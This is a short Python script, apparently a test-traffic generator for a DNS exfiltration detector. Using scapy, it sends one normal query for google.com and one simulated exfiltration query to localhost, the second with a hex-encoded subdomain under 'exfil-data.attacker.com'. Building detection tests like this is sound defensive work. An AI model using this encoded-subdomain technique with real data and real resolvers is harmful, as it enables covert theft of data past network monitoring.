import time
from scapy.all import IP, UDP, DNS, DNSQR, send

def send_test_queries():
    print("[*] Envoi de requêtes DNS de test...\n")
    
    # Légitime
    pkt_legit = IP(dst="127.0.0.1")/UDP(dport=53)/DNS(rd=1, qd=DNSQR(qname="google.com"))
    print("[+] Requête légitime : google.com")
    send(pkt_legit, verbose=0)
    time.sleep(1)

    # Suspecte
    suspicious_domain = "a8fbc394d01829e71bf39c018274a.exfil-data.attacker.com"
    pkt_malicious = IP(dst="127.0.0.1")/UDP(dport=53)/DNS(rd=1, qd=DNSQR(qname=suspicious_domain))
    print(f"[+] Simulation exfiltration : {suspicious_domain}")
    send(pkt_malicious, verbose=0)
    print("\n[✓] Terminé.")

if __name__ == '__main__':
    send_test_queries()
